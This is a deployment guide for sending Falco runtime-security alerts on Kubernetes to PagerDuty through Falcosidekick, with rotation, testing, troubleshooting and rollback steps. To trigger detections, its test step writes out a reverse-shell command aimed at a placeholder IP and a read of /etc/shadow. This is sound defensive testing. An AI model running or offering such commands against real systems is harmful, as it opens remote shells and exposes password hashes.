# Falco + PagerDuty Integration - Deployment Guide

## 📋 Prerequisites

- kubectl access to cluster
- PagerDuty integration key (Events API v2)
- Helm (if using Helm to deploy)

---

## 🚀 Deployment Steps

### Step 1: Rotate Exposed PagerDuty Key

**CRITICAL**: The previous key was exposed. Rotate it immediately:

1. Go to PagerDuty → Services → [Your Service] → Integrations
2. Find "Events API v2" integration
3. Click "Regenerate Key"
4. Copy the new key

---

### Step 2: Update Kubernetes Secret

Edit the secret manifest and add your new PagerDuty key:

```bash
# Edit the secret file
vim /tmp/falco-pagerduty-secret.yaml

# Replace YOUR_PAGERDUTY_INTEGRATION_KEY with actual key
# Then apply:
kubectl apply -f /tmp/falco-pagerduty-secret.yaml
```

**Verify**:
```bash
kubectl get secret -n falco-system falco-falcosidekick -o yaml | grep PAGERDUTY_ROUTINGKEY
```

---

### Step 3: Apply Critical Falco Rules

```bash
# Apply the critical rules ConfigMap
kubectl apply -f /tmp/falco-critical-rules.yaml

# Verify rules are loaded
kubectl get configmap -n falco-system falco-critical-rules
```

**Note**: You may need to update Falco's config to load these rules:

```bash
# Check current rules_files in Falco config
kubectl get configmap -n falco-system falco -o yaml | grep rules_files -A 5

# If needed, patch to include new rules:
kubectl patch configmap -n falco-system falco --type merge -p '
{
  "data": {
    "falco.yaml": "rules_files:\n  - /etc/falco/falco_rules.yaml\n  - /etc/falco/falco_rules.local.yaml\n  - /etc/falco/rules.d\n  - /etc/falco/critical-rules.yaml\n"
  }
}'
```

---

### Step 4: Update Falcosidekick Deployment

```bash
# Apply the deployment patch
kubectl patch deployment -n falco-system falco-falcosidekick --patch-file /tmp/falcosidekick-pagerduty-patch.yaml

# Or apply complete manifest
kubectl apply -f /tmp/falcosidekick-complete.yaml

# Wait for rollout
kubectl rollout status deployment -n falco-system falco-falcosidekick
```

**Verify**:
```bash
# Check pods are running
kubectl get pods -n falco-system -l app.kubernetes.io/name=falcosidekick

# Check logs for PagerDuty initialization
kubectl logs -n falco-system deployment/falco-falcosidekick | grep -i pagerduty
```

---

### Step 5: Test Integration

```bash
# Run test script
bash /tmp/test-falco-pagerduty.sh

# Or manually test with curl
curl -X POST https://events.eu.pagerduty.com/v2/enqueue \
  -H "Content-Type: application/json" \
  -d '{
    "payload": {
      "summary": "Falco PagerDuty Test",
      "severity": "critical",
      "source": "falco-test"
    },
    "routing_key": "YOUR_NEW_KEY_HERE",
    "event_action": "trigger"
  }'
```

**Verify in PagerDuty**:
- Check incidents dashboard
- Should see test incident

---

### Step 6: Test Real Falco Alert

Create a test pod that triggers a critical rule:

```bash
# Run a pod and attempt privilege escalation
kubectl run falco-test --image=alpine --rm -it --restart=Never -- /bin/sh

# Inside the pod, run:
sudo whoami
# OR
nc -e /bin/sh 1.2.3.4 9999
# OR
cat /etc/shadow
```

**Check**:
1. Falco logs: `kubectl logs -n falco-system daemonset/falco | grep CRITICAL`
2. Falcosidekick logs: `kubectl logs -n falco-system deployment/falcosidekick | grep PagerDuty`
3. PagerDuty dashboard for new incident

---

## 📊 Verification Checklist

| Check | Command | Expected Result |
|-------|---------|----------------|
| Secret created | `kubectl get secret -n falco-system falco-falcosidekick` | Secret exists |
| PagerDuty key set | `kubectl get secret -n falco-system falco-falcosidekick -o jsonpath='{.data.PAGERDUTY_ROUTINGKEY}' \| base64 -d` | Shows key (masked) |
| Falcosidekick running | `kubectl get pods -n falco-system -l app.kubernetes.io/name=falcosidekick` | 2/2 Running |
| Rules loaded | `kubectl logs -n falco-system daemonset/falco \| grep "Loaded rules"` | Shows rule count |
| PagerDuty connected | `kubectl logs -n falco-system deployment/falco-falcosidekick \| grep -i pagerduty` | No errors |
| Test incident created | PagerDuty dashboard | Incident visible |

---

## 🔧 Troubleshooting

### Issue: PagerDuty not receiving alerts

**Check**:
```bash
# 1. Falcosidekick logs
kubectl logs -n falco-system deployment/falco-falcosidekick | grep -iE "pagerduty|error"

# 2. Secret is correct
kubectl get secret -n falco-system falco-falcosidekick -o jsonpath='{.data.PAGERDUTY_ROUTINGKEY}' | base64 -d

# 3. Priority filtering
# CRITICAL alerts only - verify Falco is generating CRITICAL events
kubectl logs -n falco-system daemonset/falco | grep "priority.*Critical"
```

### Issue: Too many false positives

**Solution**: Tune rules whitelist:
```bash
# Edit rules ConfigMap
kubectl edit configmap -n falco-system falco-critical-rules

# Add to expected_outbound_processes or expected_outbound_connections
# Restart Falco to reload
kubectl rollout restart daemonset -n falco-system falco
```

### Issue: Falcosidekick not starting

**Check**:
```bash
kubectl describe pod -n falco-system -l app.kubernetes.io/name=falcosidekick
kubectl logs -n falco-system deployment/falco-falcosidekick --previous
```

---

## 📁 Files Created

| File | Purpose |
|------|---------|
| `/tmp/falco-pagerduty-secret.yaml` | Kubernetes Secret with PagerDuty config |
| `/tmp/falco-critical-rules.yaml` | Critical Falco rules ConfigMap |
| `/tmp/falcosidekick-pagerduty-patch.yaml` | Deployment patch for PagerDuty |
| `/tmp/falcosidekick-complete.yaml` | Complete deployment manifest |
| `/tmp/test-falco-pagerduty.sh` | Integration test script |
| `/tmp/falco-runbook.md` | On-call response runbook |

---

## 🔄 Rollback

If needed, rollback to previous state:

```bash
# Rollback Falcosidekick deployment
kubectl rollout undo deployment -n falco-system falco-falcosidekick

# Remove critical rules
kubectl delete configmap -n falco-system falco-critical-rules

# Restore original secret (if backed up)
# kubectl apply -f backup-secret.yaml
```

---

*Generated: 2026-05-10*
